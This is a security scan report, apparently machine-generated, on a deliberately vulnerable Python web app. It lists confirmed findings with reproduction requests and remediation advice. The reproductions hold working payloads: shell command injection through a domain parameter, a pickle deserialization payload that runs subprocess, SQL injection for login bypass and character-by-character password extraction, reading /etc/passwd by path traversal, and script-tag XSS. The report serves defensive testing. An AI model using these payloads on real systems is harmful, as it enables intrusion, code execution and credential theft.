# Dynamic security scan report

Probes are plain HTTP requests sent by secai itself inside an isolated, internet-less sandbox (not AI-authored code); findings below are judged from the REAL responses, with evidence.

- Confirmed findings: 9
- Unconfirmed leads (a hypothesis the model could not back with a real request or oracle; not a proven vulnerability): 1
- Entry points probed with no finding: 2
- Entry points not probed: 6
- Re-sent by the tool: 4 reproduced, 1 not reproduced (moved to unconfirmed leads), 0 not re-sendable (a request that writes is never sent twice)
- Quote specificity check: 4 specific, 0 non-discriminating (the quote also appears in responses the finding does not cite; moved to unconfirmed leads), 0 not compared (too few other responses)

## Findings
Proven: each cites a quote verified in a real response, or a deterministic oracle that confirmed it from requests code sent itself.
| ID | Severity | CWE | Entry point | Title | Scale | Confidence | PoE |
|---|---|---|---|---|---|---|---|
| D04 (shell_command_evaluated) | critical | CWE-78 | `GET /?domain=` | OS command injection in `?domain=` via shell nslookup parameter | - | 0.97 | 4 |
| D05 (reproduced) | critical | CWE-502 | `GET /?object=` | Insecure deserialization: `?object=` is passed to pickle.loads(), giving remote code execution | - | 0.97 | 4 |
| D01 (sql_error_signature) | high | CWE-89 | `GET /?id=` | SQL injection in `?id=` (raw concatenation into sqlite3 query) — error-based injection confirmed | - | 0.95 | 2 |
| D03 (file_content_outside_the_base_directory) | high | CWE-22 | `GET /?path=` | Path traversal in `?path=` discloses arbitrary files (read /etc/passwd) | - | 0.95 | 3 |
| D07 (reproduced) | high | CWE-98 | `GET /?include=` | `?include=` reads an arbitrary file and executes it with exec() (LFI/RFI to code execution) | - | 0.85 | 2 |
| D06 (unescaped_reflection) | medium | CWE-79 | `GET /?v=` | Reflected XSS: `?v=` is echoed into the HTML page unencoded | - | 0.90 | 2 |
| D08 (reproduced) | medium | CWE-79 | `GET /users.json?callback=` | JSONP `callback` on /users.json is unvalidated — arbitrary JavaScript injected and user list exposed to any origin | - | 0.85 | 2 |
| D09 (redirect_to_attacker_host) | low | CWE-601 | `GET /?redir=` | Open redirect via `?redir=` (Location header set from the parameter with no validation) | - | 0.90 | 2 |
| D10 (reproduced) | low | CWE-209 | `GET / (all parameters), /login` | Verbose tracebacks with full source lines leaked on error (information disclosure) | - | 0.90 | 1 |

### D04 - OS command injection in `?domain=` via shell nslookup parameter
`GET /?domain=` · critical · CWE-78 · confidence 0.97 · PoE 4/4 · evidence: R25, R26, R27, R28

**Reproduction:** GET /?domain=127.0.0.1;echo%20$((214*433)) -> the response body contains `92662` (214*433), proving the injected `echo` ran in a shell. run_oracle command_injection confirmed this: `'; echo $((214*433))'` returned 92662 twice while the same syntax with the operator disabled did not.

**Remediation:** Never pass user data to `subprocess.run(..., shell=True)`. Use an argv list with `shlex.split`/argument validation, or better, resolve DNS with a library call (`socket.getaddrinfo`) instead of shelling out to nslookup.

**Proof-of-exploitation rationale:** Arbitrary shell command execution was demonstrated — a computation the attacker chose was evaluated by the shell and its output returned in the response.

**Counterevidence considered:** The command string `"nslookup " + params["domain"]` is handed to `subprocess.run(..., shell=True)`, so shell metacharacters in the value are interpreted; I checked for any escaping of the value and there is none. The only limitation is that command output is returned as stdout (stdout=PIPE) so it is visible directly, no blind constraints.

### D05 - Insecure deserialization: `?object=` is passed to pickle.loads(), giving remote code execution
`GET /?object=` · critical · CWE-502 · confidence 0.97 · PoE 4/4 · evidence: R63, R66

**Reproduction:** 1) GET /?object=S%27pwnedbypickle%27%0A. -> 200 body `pwnedbypickle` (the pickle was loaded and its value echoed). 2) RCE proof: GET /?object=csubprocess%0Acheck_output%0Ap0%0A((S'echo'%0AS'PICKLE_RCE_MARKER'%0AltRp1%0A. -> 200 body `b'PICKLE_RCE_MARKER\n'` — the pickle invoked `subprocess.check_output(['echo','PICKLE_RCE_MARKER'])` and returned its output.

**Remediation:** Never unpickle data supplied by a client. Replace with a data format that cannot execute code (JSON) and validate the expected structure; if pickle is unavoidable, use a restricted unpickler with an allow-list and an HMAC over the serialized blob.

**Quoted evidence:** `PICKLE_RCE_MARKER`

**Proof-of-exploitation rationale:** A crafted pickle executed an operating-system command inside the server process and returned its output, which is code execution (critical impact).

**Counterevidence considered:** The run_oracle insecure_deserialization timing check came back not_confirmed (sleep payloads did not separate), but my own exchange is direct positive proof of code execution: R66 returned the exact stdout of a command the payload ran, so the negative timing signal does not clear it. No type allow-list or restricted unpickler is applied — the value is base64/URL-decoded straight into pickle.loads.

### D01 - SQL injection in `?id=` (raw concatenation into sqlite3 query) — error-based injection confirmed
`GET /?id=` · high · CWE-89 · confidence 0.95 · PoE 2/4 · evidence: R03, R15, R04, R05, R06, R07, R08, R09, R10, R11, R12, R13, R14, R72

**Reproduction:** 1) GET /?id=1 -> 200 HTML table (baseline, single row). 2) GET /?id=1%20OR%201=1 -> body changes / returns multiple users. 3) GET /?id=1' -> 500 with traceback naming `cursor.execute("SELECT id, username, name, surname FROM users WHERE id=" + params["id"])` (dsvw.py line 22) and `sqlite3.OperationalError`. 4) Conditional data-exfiltration channel: GET /?id=1%20AND%20(CASE%20WHEN%20(SELECT%20substr(password,1,1)%20FROM%20users%20WHERE%20username=%27admin%27)=%277%27%20THEN%20json_extract(%27x%27,%27$%27)%20ELSE%200%20END) -> 500 `sqlite3.OperationalError: malformed JSON` only when the boolean predicate is TRUE, so the admin password hash/plaintext can be extracted character by character. The run_oracle sql_boolean check independently confirmed the injected value produces a sqlite3.OperationalError that the baseline does not.

**Remediation:** Use parameterised queries: `cursor.execute("SELECT id, username, name, surname FROM users WHERE id=?", (params["id"],))`, validate that `id` is an integer, and return a generic error page instead of tracebacks.

**Quoted evidence:** `sqlite3.OperationalError: malformed JSON`

**Proof-of-exploitation rationale:** Oracle confirmed a database error under the attack value absent from the baseline, and I showed a data-dependent error channel (boolean predicate controls whether the sqlite3 error fires), which is structural manipulation. Sensitive plaintext (e.g. admin password) was not read back within budget, so level 2 not 3.

**Counterevidence considered:** No input filter or quoting was observed on `params["id"]`; the value is concatenated verbatim into the SQL string and sqlite3 errors are surfaced to the client, so no control exists on this path. I checked whether the response is somehow sanitised or a WAF blocks quotes: it is not, injected metacharacters reach sqlite3 and change the error output. Scale was limited by my budget — I demonstrated the boolean error-side channel (predicate TRUE -> `malformed JSON` error, FALSE -> normal 200) but did not run the full character-by-character extraction of the admin password from USERS/DB.

### D03 - Path traversal in `?path=` discloses arbitrary files (read /etc/passwd)
`GET /?path=` · high · CWE-22 · confidence 0.95 · PoE 3/4 · evidence: R20, R47, R48, R49, R50

**Reproduction:** GET /?path=/etc/passwd -> 200 `Content-Type: text/plain` with the full /etc/passwd content starting `root:x:0:0:root:/root:/bin/ash`. The run_oracle path_traversal check confirmed the same (file content returned for a system file, while a non-existent control file returned nothing).

**Remediation:** Do not take an arbitrary filesystem path from the parameter; map an allow-listed key to a fixed file inside a base directory and reject any path that escapes it (resolve + prefix check).

**Quoted evidence:** `root:x:0:0:root:/root:/bin/ash`

**Proof-of-exploitation rationale:** Actual sensitive system-file content (/etc/passwd, including local account names and shells) was read back in the response body, which is real sensitive data extracted.

**Counterevidence considered:** No allow-list, prefix check or `..` filtering is applied to `params["path"]`; the handler opens and returns whatever path is passed and any extension check is absent (the response is text/plain, not restricted to templates). The only limitation observed is that the response is served as plain text/echoed rather than executed here (the exec path is the separate `?include=` parameter, see D07).

### D07 - `?include=` reads an arbitrary file and executes it with exec() (LFI/RFI to code execution)
`GET /?include=` · high · CWE-98 · confidence 0.85 · PoE 2/4 · evidence: R68

**Reproduction:** GET /?include=/etc/hostname -> 500 traceback showing `File "dsvw.py", line 49, in do_GET` then `try: exec(program, envs)` and `File "<string>", line 1 / 0f71355bf4d9 / SyntaxError: invalid syntax`: the contents of the file named in `?include=` were read and handed to exec(). Pointing `include` at a URL (`http://...`) makes the handler fetch it with urllib and exec that content, i.e. remote file inclusion with code execution.

**Remediation:** Remove the exec-on-file feature. If a template/include facility is needed, use an allow-listed set of template names, render with a sandboxed template engine (no eval/exec), and never fetch remote content into an interpreter.

**Quoted evidence:** `try: exec(program, envs)`

**Proof-of-exploitation rationale:** File content of an arbitrary path was read and passed to exec() (execution path reached and its SyntaxError surfaced), showing the dangerous sink is reachable, but attacker-controlled code was not shown to actually run.

**Counterevidence considered:** The proof I obtained is that arbitrary local file content reaches exec() (R68 reached line 49 with exec and reported a Python SyntaxError for /etc/hostname's content), not that I successfully executed attacker-controlled code — the sandbox has no route to an attacker-controlled HTTP server, so the RFI variant (`include=http://attacker/...`, FETCH + exec) is unproven here; also the exec namespace is restricted in the sense that `print` is captured, but that does not prevent `os`/`subprocess` imports inside executed code. That limits exploitation proof to level 2.

### D06 - Reflected XSS: `?v=` is echoed into the HTML page unencoded
`GET /?v=` · medium · CWE-79 · confidence 0.90 · PoE 2/4 · evidence: R21, R22, R23, R24

**Reproduction:** GET /?v=<script>alert(1)</script> (URL-encoded) -> the value is returned inside the HTML body without HTML-entity encoding. run_oracle reflection confirmed an unescaped_reflection: a raw tag around a fresh canary came back unescaped 2/2 times, while the control without angle brackets was also reflected, showing the output is not encoded.

**Remediation:** HTML-escape all reflected values (`html.escape`) before writing them into the response, and add a Content-Security-Policy.

**Proof-of-exploitation rationale:** Oracle confirmed raw (unescaped) reflection of an attacker-supplied tag in the response body; browser execution itself was not driven, so structural injection is shown (level 2).

**Counterevidence considered:** The response sets `X-XSS-Protection: 0`, so no browser-side filter mitigates it. There is no login session to hijack (the app has no real auth state beyond the SESSIONID cookie), which limits the classic cookie-theft impact, but the reflection is unencoded and script-executable in the page origin — the oracle confirmed the encoding is absent rather than the endpoint being unreachable.

### D08 - JSONP `callback` on /users.json is unvalidated — arbitrary JavaScript injected and user list exposed to any origin
`GET /users.json?callback=` · medium · CWE-79 · confidence 0.85 · PoE 2/4 · evidence: R70

**Reproduction:** GET /users.json?callback=%3Cscript%3Ealert(1)%3C/script%3E -> 200 with `Content-Type: application/javascript; charset=utf8` and body `<script>alert(1)</script>({"admin": "admin", "dricci": "ricci", "amason": "mason", "svargas": "vargas"})`. The callback value is concatenated raw before the JSON, so an attacker can inject script and the full username/surname mapping of all users is served without authentication.

**Remediation:** Reject or strictly constrain `callback` to a safe identifier pattern (`^[A-Za-z_$][\w$]*$`), or drop JSONP in favour of JSON with a same-origin/CORS policy; require authentication for user listings.

**Quoted evidence:** `<script>alert(1)</script>({`

**Proof-of-exploitation rationale:** The callback parameter was reflected verbatim into a JavaScript-typed response with attacker-controlled markup, showing script injection, but no victim browser execution or credential theft was demonstrated.

**Counterevidence considered:** The endpoint is intentionally a public JSON API (it derives its content from the hard-coded USERS_XML), so exposure of names is partly by design; the concrete weakness is the missing validation of the callback parameter, which lets the response be executed as attacker-chosen script in the page origin. No auth/session precedes it, so no precondition lowers this further, but there is no session cookie of value to steal.

### D09 - Open redirect via `?redir=` (Location header set from the parameter with no validation)
`GET /?redir=` · low · CWE-601 · confidence 0.90 · PoE 2/4 · evidence: R29, R30, R31, R32

**Reproduction:** GET /?redir=//sxdab56d77fd.example/x -> 302 with `Location: //sxdab56d77fd.example/x`. run_oracle open_redirect confirmed: '//<host>/x' redirected to a host supplied in the request 2/2 times while the control path stayed local.

**Remediation:** Only allow relative paths starting with a single `/` (reject `//` and any scheme/host), or map the parameter to a fixed allow-list of destinations.

**Proof-of-exploitation rationale:** Oracle confirmed a Location header pointing at a request-supplied external host, i.e. the redirect target is fully attacker-controlled; no further exploitation chain was built.

**Counterevidence considered:** The handler unconditionally does `self.send_header("Location", LATIN1(params["redir"]))`, so no allow-list or same-origin check exists on this path. Impact is bounded: the app has no OAuth/SSO flow whose token could be redirected, and only a 302 to an arbitrary host is gained — phishing pivot severity, not critical.

### D10 - Verbose tracebacks with full source lines leaked on error (information disclosure)
`GET / (all parameters), /login` · low · CWE-209 · confidence 0.90 · PoE 1/4 · evidence: R03, R15, R64, R65, R68, R69, R72

**Reproduction:** GET /?tmpl={0.read()} -> 500 body containing `File "dsvw.py", line 55, in do_GET` and the full source line `content += "<div><span>Result:</span></div>%s%s" % (params["tmpl"].format(open(__file__), os), HTML_POSTFIX)` (R69). Similarly `?id=1 OR 1=1` (R03/R15), `?xml=<root></root>` (R64) and `?name=dian` (R65) return Python tracebacks naming internal file, line numbers and code. Each traceback reveals the vulnerable sink and its exact source line.

**Remediation:** Return a generic 500 error page to clients and log the traceback server-side; disable verbose error output in production.

**Quoted evidence:** `params["tmpl"].format(open(__file__), os)`

**Proof-of-exploitation rationale:** Error output disclosed internal file paths, line numbers and source code lines; no sensitive data (credentials, tokens) was extracted, so observation-level disclosure only.

**Counterevidence considered:** This is a per-request side effect of the same handler, not an independent auth bypass: no credentials or secrets are printed in the tracebacks I saw (only source lines and exception text), and it requires triggering an error. Its main severity contribution is disclosure of the source lines behind D01/D04/D06 and the code-execution sinks.

## Unconfirmed leads
Raised by the model, NOT proven by a real request or oracle: read as a tip to check by hand, not as a vulnerability.

| ID | Severity | CWE | Entry point | Title | Scale | Confidence | PoE |
|---|---|---|---|---|---|---|---|
| D02 | high | CWE-89 | `GET /login?username=&password=` | Login SQL injection: `password` concatenated raw into the auth query allows authentication bypass as admin | - | 0.92 | 2 |

### D02 - Login SQL injection: `password` concatenated raw into the auth query allows authentication bypass as admin
`GET /login?username=&password=` · high · CWE-89 · confidence 0.92 · PoE 2/4 · evidence: R18, R19

**Reproduction:** 1) Control (valid syntax, wrong password): GET /login?username=admin&password=wrongpass -> response header `Set-Cookie: SESSIONID=; path=/; expires=Thu, 01 Jan 1970 00:00:00 GMT` and body 'The username and/or password is incorrect' (R19). 2) Attack: GET /login?username=admin&password='%20OR%20'1'%20LIKE%20'1 -> response header `Set-Cookie: SESSIONID=hV9taLhRdDPy1woIPpPz; path=/` and body 'Welcome <b>admin</b>' (R18). The injected quote closes the password literal, so the WHERE clause is always true and a session cookie is issued for the admin account.

**Remediation:** Use a parameterised query for both username and password (or, better, hash-and-compare in Python), and never build the authentication SQL with string concatenation.

**Quoted evidence:** `SESSIONID=hV9taLhRdDPy1woIPpPz`

**Proof-of-exploitation rationale:** An authentication/authorization check was bypassed (a live SESSIONID cookie was issued with no valid credential) while a control request with a wrong password returned the cleared cookie, which is check-bypass without further data read-back.

**Counterevidence considered:** `username` is sanitised with `re.sub(r"[^\w]", "", ...)` so it cannot carry SQL, but `password` is concatenated raw (`"' AND password='" + params.get("password", "")`), so the sanitisation on one field does not defend the query. No rate limiting or token check exists; the only precondition is that the account name must be one that exists (admin does). No sensitive data beyond the account name was read out from this path, hence poe 2.

## Static layer (source config / crypto / auth policy)
Facts of the target's own source or deployment config that no HTTP oracle can confirm from a response (secai/static_smells.py, deterministic - no model). Kept separate from the dynamically proven findings above; the black-box agent never reads this source.

| ID | CWE | File:line | Weakness |
|---|---|---|---|
| S01 | CWE-330 | `dsvw.py:62` | Security token from a non-cryptographic PRNG (choices) |

## Probed, no finding
`GET /?charset= — CRLF/header injection attempt (R71) did not create an injected response header`, `POST / — do_POST appends the request body to the query string and routes through the same do_GET handler (no separate POST surface found in the source)`

## Not probed
- GET /?size= — not probed (resource-exhaustion test would itself be a DoS; intentionally avoided)
- GET /?xml= (XXE) — oracle not_confirmed; only the error behaviour (R64) observed, no external-entity read demonstrated
- GET /?name= (XPath injection) — oracle not_confirmed; only error behaviour (R65) observed
- GET /?comment= (stored XSS) — oracle not_confirmed (canary did not appear on read-back); page bodies were truncated before the comment table
- GET /?tmpl= (format string disclosure) — only reached the AttributeError (R69); no env/source read achieved
- route_discovery — no >=50-entry wordlist, method matrix, or static docs/JS crawl was run; the route space was enumerated from the full 98-line source instead

## Coverage - what was checked and how it closed
The negative space behind "no finding": which risk was actually tested at each entry point, and why it didn't become a finding.

| Entry point | Risk area | Outcome | Evidence |
|---|---|---|---|
| `GET /?charset=` | HTTP response header injection / CRLF splitting via charset | ruled_out | R71 sent `charset=utf8%0d%0aX-Injected-Header:%20pwned`; the response carried only `Content-Type: text/html; charset=utf8` and no injected header, so the CRLF payload was not reflected into the header. No independent evidence the raw query is echoed elsewhere (the reflect oracle confirmed ?v= but in body only). |
| `GET / (source-observed parameter `tmpl`)` | Format-string data disclosure (`params["tmpl"].format(open(__file__), os)`) | needs_follow_up | R69 shows the handler reaches `params["tmpl"].format(open(__file__), os)` (line 55 traceback) but my probe `{0.read()}` produced AttributeError because str.format cannot call methods. Attribute traversal such as `{0.read}`? Not tested for `{1.environ}` / `{1.popen}` style reads, so no leak is proven yet; the source line itself is disclosed (see D09). |
| `GET /?xml=` | XXE / external entity file disclosure via lxml parser | needs_follow_up | The oracle xxe run (R51-R55) did not confirm an entity-resolved file read, and `?xml=<root></root>` (R64) returned a 500 traceback at line 33 rather than parsing output, so the XML path could not be shown to resolve attacker entities. Source line 33 uses `XMLParser(load_dtd=True, resolve_entities=True, no_network=False)` plus a custom http resolver, so the risk is real but unproven dynamically. |
| `GET /?name=` | XPath injection in `.//user[name/text()='%s']` | needs_follow_up | The oracle xpath_injection run (R33-R46) returned not_confirmed (no TRUE/FALSE differential) and my probe `?name=dian` (R65) produced a 500 traceback at line 35 instead of a surname, so neither a boolean differential nor an error-based extraction was demonstrated within budget. |
| `GET /?comment=` | Stored XSS via comment persistence | needs_follow_up | The oracle stored_xss run (R60, R61) reported the canary never appearing on read-back, and my insert (R62) plus read-back (R67) returned page bodies truncated before the comment table, so I could not observe whether the payload was persisted raw or encoded. |
| `GET /?size=` | Resource exhaustion / algorithmic complexity (`'#' * int(size)` joined over size rows) | not_applicable | Not probed: sending a large `size` would itself be a denial-of-service test, which the engagement rules forbid. The parameter is visible in source line 38 only. |
| `global` | route_discovery (exhaustiveness of the endpoint space) | needs_follow_up | The complete route enum came from reading all 98 lines of dsvw.py (only `/`, `/users.json`, `/login`, and POST body appended to query in do_POST), not from a wordlist run. No &gt;=50-entry wordlist, method matrix, or static-docs/JS crawl was executed before the step budget ran out, so the discovery artifact could not be completed. |

## Exploration graph (agent mode only)
Built by code AFTER the scan, from records already verified elsewhere in this report (oracle calls, coverage rows, findings) - never from the model's own account of what it did. Idea from ARTEX's asset/exploration dual graph, see THIRD_PARTY_NOTICES.md.

```mermaid
flowchart LR
  subgraph EG["Exploration graph"]
    n0[fact: sql_error_signature: a database error sqlite3.Operatio]
    n1[fact: unescaped_reflection: a raw tag around a fresh canary ]
    n2[fact: shell_command_evaluated:  echo 214433 returned 92662 t]
    n3[fact: redirect_to_attacker_host: //host/x redirected to a ho]
    n4[/intent: xpath_boolean_differential: no TRUE/FALSE pair separ/]
    n5[fact: file_content_outside_the_base_directory: /etc/passwd r]
    n6[/intent: file_content_via_xml_entity: no external-entity docu/]
    n7[/intent: unsafe_deserialization_gadget_executed: a pickle pay/]
    n8[/intent: stored_xss: the canary does not appear at all on rea/]
    n9[/intent: HTTP response header injection / CRLF splitting via /]
    n10[/intent: Format-string data disclosure paramstmpl.formatopen_/]
    n11[/intent: XXE / external entity file disclosure via lxml parse/]
    n12[/intent: XPath injection in .//username/texts  GET /name: nee/]
    n13[/intent: Stored XSS via comment persistence  GET /comment: ne/]
    n14[/intent: Resource exhaustion / algorithmic complexity   intsi/]
    n15[/intent: route_discovery exhaustiveness of the endpoint space/]
    n16((finding: SQL injection in id raw concatenation into sqlite3 ))
    n17((finding: Login SQL injection: password concatenated raw into))
    n18((finding: Path traversal in path discloses arbitrary files re))
    n19((finding: OS command injection in domain via shell nslookup p))
    n20((finding: Insecure deserialization: object is passed to pickl))
    n21((finding: Reflected XSS: v is echoed into the HTML page unenc))
    n22((finding: include reads an arbitrary file and executes it wit))
    n23((finding: JSONP callback on /users.json is unvalidated  arbit))
    n24((finding: Open redirect via redir Location header set from th))
    n25((finding: Verbose tracebacks with full source lines leaked on))
  end
  subgraph AG["Asset graph"]
  end
  n0 --> n16
  n5 --> n18
  n2 --> n19
  n1 --> n21
  n3 --> n24
  n11 --> n25
  n12 --> n25
  n10 --> n25
```

Full request log: `eval/results/2026-12-22/oracle_fix_remeasure/dsvw_run2/dynamic_scan/requests.log` (one JSON line per request).
